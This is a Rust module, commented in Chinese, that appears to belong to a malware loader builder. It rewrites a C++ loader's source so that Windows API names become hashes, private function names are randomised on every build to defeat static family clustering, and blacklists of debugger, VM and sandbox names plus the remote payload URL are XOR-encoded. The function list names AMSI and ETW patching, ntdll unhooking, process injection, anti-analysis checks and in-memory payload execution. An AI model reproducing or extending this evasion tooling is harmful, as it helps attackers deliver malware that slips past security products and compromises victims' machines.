//! 隐蔽性增强：源码级字符串去明文（G1）与每构建多态（G4）。
//!
//! 两项都在**生成期**改 `loader.cpp` 源码，不引入新的运行时依赖：
//!
//! - [`harden_strings`]：把 `R(k32, "VirtualAlloc")` 改写成
//!   `R_H(k32, H_VIRTUALALLOC)`，并在源码里插入 `#define H_*` 数值常量。
//!   产物里不再残留 API 名字面量；`api_by_hash` 逻辑与调用约定完全不变。
//! - [`polymorph`]：把文件内私有函数名整体替换成每构建随机的标识符，
//!   让两次构建的 loader 本体在函数名层面就不同（对抗家族静态聚类）。
//!
//! 两条铁律（改这里前先读）：
//! 1. `djb2` 必须与 `loader.cpp` 的实现**逐位一致**：`h = h*33 + tolower(c)`，
//!    注意大写字母先转小写 —— 不一致会让 `api_by_hash` 全部返回 NULL。
//! 2. `polymorph` 的重命名表**不能**包含任何跨翻译单元的名字：
//!    `extern "C"` 数据符号（`g_*`）、`guard_rule_t`、`obf_wstr_t`、
//!    以及入口 `main/WinMain/DllMain/Run/Load`。
//!    漏一个就是链接错误（好在编译器会立刻报）。

/* ============================ djb2 ============================ */

/// 与 `loader.cpp` 的 `djb2()` 完全一致：ASCII 大写先转小写，`h = h*33 + c`。
pub fn djb2(s: &str) -> u32 {
    let mut h: u32 = 5381;
    for &b in s.as_bytes() {
        let mut c = b;
        if c.is_ascii_uppercase() {
            c += 32;
        }
        h = h.wrapping_mul(33).wrapping_add(c as u32);
    }
    h
}

/// API 名 → 宏标识符（大写，非字母数字转下划线）。
fn ident_of(name: &str) -> String {
    name.chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() {
                c.to_ascii_uppercase()
            } else {
                '_'
            }
        })
        .collect()
}

/* ============================ 源码扫描小工具 ============================ */

/// 判断 `src[i..]` 是否以标识符 `word` 开头，且前一个字符不是标识符字符。
fn at_ident(src: &str, i: usize, word: &str) -> bool {
    if !src[i..].starts_with(word) {
        return false;
    }
    if i > 0 {
        let prev = src.as_bytes()[i - 1] as char;
        if prev.is_ascii_alphanumeric() || prev == '_' {
            return false;
        }
    }
    true
}

/// 解析从 `i`（指向 `"`）开始的简单字符串字面量，返回 (内容, 结束位置+1)。
/// 只接受不含转义的字面量 —— 本项目里 API 名都是这种。
fn parse_literal(src: &str, i: usize) -> Option<(String, usize)> {
    let b = src.as_bytes();
    if b.get(i) != Some(&b'"') {
        return None;
    }
    let mut j = i + 1;
    let mut out = String::new();
    while j < b.len() {
        match b[j] {
            b'"' => return Some((out, j + 1)),
            b'\\' => return None, // 转义字面量不处理，保持原样
            c => {
                out.push(c as char);
                j += 1;
            }
        }
    }
    None
}

/// 从 `open`（指向 `(`）找匹配的 `)`，返回其下标。
fn matching_paren(src: &str, open: usize) -> Option<usize> {
    let b = src.as_bytes();
    if b.get(open) != Some(&b'(') {
        return None;
    }
    let mut depth = 0i32;
    let mut j = open;
    while j < b.len() {
        match b[j] {
            b'(' => depth += 1,
            b')' => {
                depth -= 1;
                if depth == 0 {
                    return Some(j);
                }
            }
            _ => {}
        }
        j += 1;
    }
    None
}

/// 在 `[from, to)` 内按顶层逗号切分，返回两段的下标。
fn split_top_comma(src: &str, from: usize, to: usize) -> Option<(usize, usize)> {
    let b = src.as_bytes();
    let mut depth = 0i32;
    let mut j = from;
    while j < to {
        match b[j] {
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth -= 1,
            b',' if depth == 0 => return Some((j, j + 1)),
            _ => {}
        }
        j += 1;
    }
    None
}

/* ============================ G1：字符串去明文 ============================ */

/// 把源码里的 API 名字面量替换成数值哈希常量，并插入 `#define H_*` 块。
///
/// 处理三种形态（覆盖 `loader.cpp` 的全部用法）：
/// 1. `R(<expr>, "Name")` → `R_H(<expr>, H_NAME)`
/// 2. `djb2("Name")`      → `H_NAME`
/// 3. `resolve_ssn("Name")` / `resolve_ssn_disk("Name", k32)`
///                        → `resolve_ssn_h(H_NAME)` / `resolve_ssn_disk_h(H_NAME, k32)`
pub fn harden_strings(src: &str) -> String {
    use std::collections::BTreeMap;
    let mut defs: BTreeMap<String, u32> = BTreeMap::new();
    let mut out = String::with_capacity(src.len() + 8192);
    let b = src.as_bytes();
    let mut i = 0usize;

    while i < b.len() {
        if let Some((repl, next)) = try_rewrite_r(src, i, &mut defs) {
            out.push_str(&repl);
            i = next;
            continue;
        }
        if let Some((repl, next)) = try_rewrite_djb2(src, i, &mut defs) {
            out.push_str(&repl);
            i = next;
            continue;
        }
        if let Some((repl, next)) = try_rewrite_resolve(src, i, &mut defs) {
            out.push_str(&repl);
            i = next;
            continue;
        }
        let n = utf8_len(b[i]);
        let n = n.min(src.len() - i);
        out.push_str(&src[i..i + n]);
        i += n;
    }

    let mut block = String::from(
        "\n/* --- auto-generated: API name hashes (no plaintext API names in .rdata) --- */\n\
         #define R_H(mod, h) api_by_hash(mod, (DWORD)(h))\n",
    );
    for (n, h) in &defs {
        block.push_str(&format!("#define H_{n} 0x{h:08X}u\n"));
    }
    insert_after_r_macro(&mut out, block)
}

/// 形态 1：`R(<expr>, "Name")` → `R_H(<expr>, H_NAME)`
fn try_rewrite_r(
    src: &str,
    i: usize,
    defs: &mut std::collections::BTreeMap<String, u32>,
) -> Option<(String, usize)> {
    let b = src.as_bytes();
    if !at_ident(src, i, "R") || b.get(i + 1) != Some(&b'(') {
        return None;
    }
    let close = matching_paren(src, i + 1)?;
    let (comma, arg2) = split_top_comma(src, i + 2, close)?;
    let a2_start = arg2 + (src[arg2..close].len() - src[arg2..close].trim_start().len());
    let (name, endq) = parse_literal(src, a2_start)?;
    if name.is_empty() || !src[endq..close].trim().is_empty() {
        return None;
    }
    defs.insert(ident_of(&name), djb2(&name));
    Some((
        format!("R_H({}, H_{})", src[i + 2..comma].trim(), ident_of(&name)),
        close + 1,
    ))
}

/// 形态 2：`djb2("Name")` → `H_NAME`
fn try_rewrite_djb2(
    src: &str,
    i: usize,
    defs: &mut std::collections::BTreeMap<String, u32>,
) -> Option<(String, usize)> {
    let b = src.as_bytes();
    if !at_ident(src, i, "djb2") || b.get(i + 4) != Some(&b'(') {
        return None;
    }
    let (name, endq) = parse_literal(src, i + 5)?;
    let mut j = endq;
    while j < b.len() && (b[j] as char).is_whitespace() && b[j] != b'\n' {
        j += 1;
    }
    if b.get(j) != Some(&b')') {
        return None;
    }
    defs.insert(ident_of(&name), djb2(&name));
    Some((format!("H_{}", ident_of(&name)), j + 1))
}

/// 形态 3：`resolve_ssn("X")` / `resolve_ssn_disk("X", rest)`
///         → `resolve_ssn_h(H_X)` / `resolve_ssn_disk_h(H_X, rest)`
fn try_rewrite_resolve(
    src: &str,
    i: usize,
    defs: &mut std::collections::BTreeMap<String, u32>,
) -> Option<(String, usize)> {
    let b = src.as_bytes();
    for fname in ["resolve_ssn_disk", "resolve_ssn"] {
        if !at_ident(src, i, fname) {
            continue;
        }
        let mut p = i + fname.len();
        while p < b.len() && (b[p] as char).is_whitespace() {
            p += 1;
        }
        if b.get(p) != Some(&b'(') {
            return None;
        }
        let (name, endq) = parse_literal(src, p + 1)?;
        let close = matching_paren(src, p)?;
        defs.insert(ident_of(&name), djb2(&name));
        // 第二个参数前面那个逗号已经吃掉了，rest 里可能还留着它
        let rest = src[endq..close].trim().trim_start_matches(',').trim();
        let tail = if rest.is_empty() {
            String::new()
        } else {
            format!(", {rest}")
        };
        return Some((
            format!("{fname}_h(H_{}{tail})", ident_of(&name)),
            close + 1,
        ));
    }
    None
}

/// 把 `block` 插到 `#define R(mod, fn)` 那一行之后。
/// UTF-8 首字节 → 该字符的字节数（非法字节按 1 处理，保证前进）。
fn utf8_len(b: u8) -> usize {
    if b < 0x80 {
        1
    } else if b >> 5 == 0b110 {
        2
    } else if b >> 4 == 0b1110 {
        3
    } else if b >> 3 == 0b11110 {
        4
    } else {
        1
    }
}

fn insert_after_r_macro(rewritten: &mut String, block: String) -> String {
    const NEEDLE: &str = "#define R(mod, fn)";
    if let Some(pos) = rewritten.find(NEEDLE) {
        let line_end = rewritten[pos..]
            .find('\n')
            .map(|o| pos + o + 1)
            .unwrap_or(rewritten.len());
        rewritten.insert_str(line_end, &block);
    }
    std::mem::take(rewritten)
}

/* ============================ G4：每构建多态 ============================ */

/// 允许重命名的标识符（全部是文件内私有、且不被生成的其他翻译单元引用）。
const RENAMEABLE: &[&str] = &[
    "loader_main", "fatal", "logf_", "log_open", "verify_marker_path", "verify_trace",
    "verify_only", "get_peb", "djb2", "djb2w", "mod_by_hash", "api_by_hash",
    "mod_full_path", "ssn_from_stub", "cmp_rva", "ssn_halos_gate", "make_stub",
    "resolve_ssn", "resolve_ssn_disk", "read_ntdll_file", "rva2off", "file_export",
    /* harden_strings 在 polymorph 之前跑，会把调用点改写成 *_h 形式；
     * 这三个名字也必须一起改名，否则「每构建私有函数名全变」有 3 个漏网。 */
    "resolve_ssn_h", "resolve_ssn_disk_h",
    "pe_sections", "unhook_ntdll", "patch_etw", "patch_etwti", "patch_amsi",
    "find_syscall_gadget", "stomp_alloc", "hexval", "uuid_decode", "b64_decode",
    "b32_decode", "read_whole", "looks_text", "load_file_payload", "sha256_block",
    "sha256_init", "sha256_update", "sha256_final", "sha256_bytes", "hmac_sha256",
    "resolve_exe_path", "guard_check", "cpu_hypervisor", "wcs_has_ci",
    "process_blacklisted", "enum_window_cb", "window_blacklisted", "idle_suspicious",
    "anti_hit", "anti_analysis", "anti_user", "anti_disk", "anti_clock", "anti_reg_vm",
    "anti_no_mouse", "tool_hit", "win_hit", "vm_hit", "deobf_w4", "deobf_a4",
    "read_sidecar", "read_local_payload", "deobf_str", "download_one",
    "download_to_memory", "read_url_sidecar", "exec_payload", "chacha_block",
    "chacha20_apply", "rd32", "rotl32", "cc_qr", "to_wide", "find_pid",
    "inject_payload", "inject_section", "veh_probe", "open_decoy", "dll_autorun",
    "hwbp_arm", "hwbp_veh",
];

/// 把 [`RENAMEABLE`] 里的标识符逐构建替换成随机名字。
///
/// 跳过：字符串字面量、字符字面量、`//` 与 `/* */` 注释 —— 避免改坏日志文案
/// 与把注释里的说明也改掉（虽然那不会影响编译，但会让 `MACLOADER_KEEP`
/// 保留下来的中间源码难以阅读）。
pub fn polymorph(src: &str) -> String {
    use std::collections::HashMap;
    let mut map: HashMap<&str, String> = HashMap::new();
    for name in RENAMEABLE {
        map.insert(
            name,
            format!("f{:08x}", (crate::builder::rng::rand_u64() & 0xffff_ffff) as u32),
        );
    }

    let b = src.as_bytes();
    let mut out = String::with_capacity(src.len());
    let mut i = 0usize;
    while i < b.len() {
        // 注释
        if b[i] == b'/' && b.get(i + 1) == Some(&b'/') {
            let end = src[i..].find('\n').map(|o| i + o).unwrap_or(b.len());
            out.push_str(&src[i..end]);
            i = end;
            continue;
        }
        if b[i] == b'/' && b.get(i + 1) == Some(&b'*') {
            let end = src[i + 2..].find("*/").map(|o| i + 2 + o + 2).unwrap_or(b.len());
            out.push_str(&src[i..end]);
            i = end;
            continue;
        }
        // 字符串 / 字符字面量
        if b[i] == b'"' || b[i] == b'\'' {
            let q = b[i];
            let mut j = i + 1;
            while j < b.len() {
                if b[j] == b'\\' {
                    j += 2;
                    continue;
                }
                if b[j] == q {
                    j += 1;
                    break;
                }
                j += 1;
            }
            out.push_str(&src[i..j.min(b.len())]);
            i = j;
            continue;
        }
        // 标识符
        if (b[i] as char).is_ascii_alphabetic() || b[i] == b'_' {
            let start = i;
            while i < b.len()
                && ((b[i] as char).is_ascii_alphanumeric() || b[i] == b'_')
            {
                i += 1;
            }
            let word = &src[start..i];
            match map.get(word) {
                Some(r) => out.push_str(r),
                None => out.push_str(word),
            }
            continue;
        }
        let n = utf8_len(b[i]).min(b.len() - i);
        out.push_str(&src[i..i + n]);
        i += n;
    }
    out
}

/* ============================ 混淆宽字符串表 ============================ */

/// 生成 `strob.cpp`：把黑名单字符串以 4 字节轮换 XOR 的形式放进独立翻译单元。
///
/// 表结构必须与 `loader.cpp` 的 `obf_wstr_t` 完全一致（字段顺序/类型）。
/// 三张表：进程名、窗口标题、VM 注册表痕迹。
pub fn gen_strob(tool: &[&str], win: &[&str], vm: &[&str], user: &[&str]) -> String {
    use crate::builder::rng::rand_byte;
    let mut src = String::from(
        "/* auto-generated: obfuscated wide-string tables (XOR, 4-byte rotating key) */\n\
         struct obf_wstr_t { const unsigned char *p; const unsigned char *k; unsigned int n; };\n",
    );

    let mut emit = |prefix: &str, list: &[&str], table: &str| -> usize {
        let mut entries = String::new();
        for (idx, s) in list.iter().enumerate() {
            let key: [u8; 4] = [rand_byte(), rand_byte(), rand_byte(), rand_byte()];
            let mut bytes: Vec<u8> = s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
            bytes.extend_from_slice(&[0, 0]);
            for (i, b) in bytes.iter_mut().enumerate() {
                *b ^= key[i % 4];
            }
            let body: Vec<String> = bytes.iter().map(|b| format!("0x{b:02X}")).collect();
            src.push_str(&format!(
                "extern \"C\" const unsigned char {prefix}{idx}[] = {{ {} }};\n\
                 extern \"C\" const unsigned char {prefix}{idx}k[4] = {{ 0x{:02X},0x{:02X},0x{:02X},0x{:02X} }};\n",
                body.join(","), key[0], key[1], key[2], key[3]
            ));
            entries.push_str(&format!(
                "  {{ {prefix}{idx}, {prefix}{idx}k, {} }},\n",
                bytes.len()
            ));
        }
        src.push_str(&format!(
            "extern \"C\" const obf_wstr_t {table}[] = {{\n{entries}}};\n\
             extern \"C\" const unsigned int {table}_n = {};\n",
            list.len()
        ));
        list.len()
    };

    emit("s_t", tool, "g_obf_tool");
    emit("s_w", win, "g_obf_win");
    emit("s_v", vm, "g_obf_vm");
    emit("s_u", user, "g_obf_user");
    src
}

/// 生成加密的远程 URL 符号（替代明文 `g_remote_url`）。
pub fn gen_remote_obf(url: &str) -> String {
    use crate::builder::rng::rand_byte;
    let key: [u8; 4] = [rand_byte(), rand_byte(), rand_byte(), rand_byte()];
    let mut bytes: Vec<u8> = url.as_bytes().to_vec();
    bytes.push(0);
    for (i, b) in bytes.iter_mut().enumerate() {
        *b ^= key[i % 4];
    }
    let body: Vec<String> = bytes.iter().map(|b| format!("0x{b:02X}")).collect();
    format!(
        "extern \"C\" const unsigned char g_remote_url_obf[] = {{ {} }};\n\
         extern \"C\" const unsigned char g_remote_url_k[4] = {{ 0x{:02X},0x{:02X},0x{:02X},0x{:02X} }};\n\
         extern \"C\" const unsigned int g_remote_url_n = {};\n",
        body.join(","), key[0], key[1], key[2], key[3], bytes.len()
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn djb2_matches_loader_lowercasing() {
        // loader.cpp 的 djb2 把 ASCII 大写转小写后再算，所以大小写不同但哈希相同。
        assert_eq!(djb2("VirtualAlloc"), djb2("virtualalloc"));
        assert_ne!(djb2("VirtualAlloc"), djb2("VirtualAlloc2"));
        // 经典 djb2 值（配合转小写的变体）：空串 = 5381
        assert_eq!(djb2(""), 5381);
    }

    #[test]
    fn harden_rewrites_r_calls_and_inserts_defines() {
        let src = "#define R(mod, fn) api_by_hash(mod, djb2(fn))\n\
                   static void f(void){ FARPROC p = R(k32, \"VirtualAlloc\"); }\n";
        let out = harden_strings(src);
        assert!(out.contains("R_H(k32, H_VIRTUALALLOC)"), "{out}");
        assert!(out.contains("#define H_VIRTUALALLOC 0x"), "{out}");
        assert!(out.contains("#define R_H(mod, h)"), "{out}");
        assert!(!out.contains("\"VirtualAlloc\""), "API 名必须消失: {out}");
    }

    #[test]
    fn harden_rewrites_djb2_and_resolve_ssn() {
        let src = "#define R(mod, fn) api_by_hash(mod, djb2(fn))\n\
                   static HMODULE m(void){ return mod_by_hash(djb2(\"ntdll.dll\")); }\n\
                   static LONG s(void){ return resolve_ssn(\"NtProtectVirtualMemory\"); }\n\
                   static LONG d(HMODULE k){ return resolve_ssn_disk(\"NtAllocateVirtualMemory\", k); }\n";
        let out = harden_strings(src);
        assert!(out.contains("mod_by_hash(H_NTDLL_DLL)"), "{out}");
        assert!(out.contains("resolve_ssn_h(H_NTPROTECTVIRTUALMEMORY)"), "{out}");
        assert!(out.contains("resolve_ssn_disk_h(H_NTALLOCATEVIRTUALMEMORY, k)"), "{out}");
        assert!(!out.contains("NtProtectVirtualMemory\""), "{out}");
    }

    #[test]
    fn harden_leaves_other_strings_alone() {
        let src = "#define R(mod, fn) api_by_hash(mod, djb2(fn))\n\
                   static void g(HMODULE k){ LoadLibraryA(\"amsi.dll\"); logf_(\"[1] ok\"); }\n\
                   static int n = R(k32, \"Sleep\");\n";
        let out = harden_strings(src);
        assert!(out.contains("LoadLibraryA(\"amsi.dll\")"), "非 API 名不动: {out}");
        assert!(out.contains("\"[1] ok\""), "{out}");
        assert!(out.contains("R_H(k32, H_SLEEP)"), "{out}");
    }

    #[test]
    fn harden_keeps_utf8_comments_intact() {
        let src = "#define R(mod, fn) api_by_hash(mod, djb2(fn))\n\
                   /* 中文注释：解析 API */\n\
                   static int x = R(k32, \"Sleep\");\n";
        let out = harden_strings(src);
        assert!(out.contains("中文注释"), "{out}");
        assert!(out.contains("H_SLEEP"), "{out}");
    }

    #[test]
    fn harden_is_idempotent_on_second_pass() {
        // 第二次再跑不应该把 H_ 前缀的名字当字符串（本来就无字面量残留）
        let src = "#define R(mod, fn) api_by_hash(mod, djb2(fn))\n\
                   static int x = R(k32, \"Sleep\");\n";
        let once = harden_strings(src);
        let twice = harden_strings(&once);
        assert!(!twice.contains("\"Sleep\""), "{twice}");
        assert_eq!(once.matches("H_SLEEP").count(), twice.matches("H_SLEEP").count());
    }

    #[test]
    fn polymorph_renames_functions_but_not_literals_or_globals() {
        let src = "static void anti_analysis(void) {}\n\
                   static const char *msg = \"anti_analysis failed\";\n\
                   extern \"C\" const unsigned char g_embed_key = 0;\n\
                   int main(void) { anti_analysis(); return 0; }\n";
        let out = polymorph(src);
        assert!(!out.contains("static void anti_analysis("), "定义应被改名: {out}");
        assert!(out.contains("\"anti_analysis failed\""), "字面量不能被改: {out}");
        assert!(out.contains("g_embed_key"), "extern 符号不能改: {out}");
        assert!(out.contains("int main("), "入口不能改: {out}");
        // 调用点必须与定义一起改（两次出现相同新名）
        let renamed: Vec<&str> = out
            .split(|c: char| !c.is_ascii_alphanumeric() && c != '_')
            .filter(|w| w.starts_with('f') && w.len() == 9)
            .collect();
        assert!(renamed.len() >= 2, "定义与调用应同时改名: {out}");
    }

    #[test]
    fn polymorph_skips_comments() {
        let src = "/* anti_analysis 在这里只是注释 */\nstatic void anti_analysis(void) {}\n";
        let out = polymorph(src);
        assert!(out.contains("/* anti_analysis 在这里只是注释 */"), "{out}");
    }

    #[test]
    fn strob_table_has_matching_shape() {
        let s = gen_strob(&["x64dbg", "vmtoolsd"], &["Process Monitor"], &["vmware"], &["sandbox"]);
        assert!(s.contains("g_obf_tool[]"), "{s}");
        assert!(s.contains("g_obf_user_n = 1"), "{s}");
        assert!(s.contains("g_obf_tool_n = 2"), "{s}");
        assert!(s.contains("g_obf_win_n = 1"), "{s}");
        assert!(s.contains("g_obf_vm_n = 1"), "{s}");
        // 明文不能出现在生成的 TU 里
        assert!(!s.contains("x64dbg"), "明文串必须消失: {s}");
        // 每个条目都带 4 字节 key
        assert_eq!(s.matches("k[4] = {").count(), 5, "{s}");
    }

    #[test]
    fn remote_obf_hides_url() {
        let s = gen_remote_obf("https://example.test/a.bin");
        assert!(s.contains("g_remote_url_obf[]"), "{s}");
        assert!(!s.contains("example.test"), "URL 明文必须消失: {s}");
    }
}
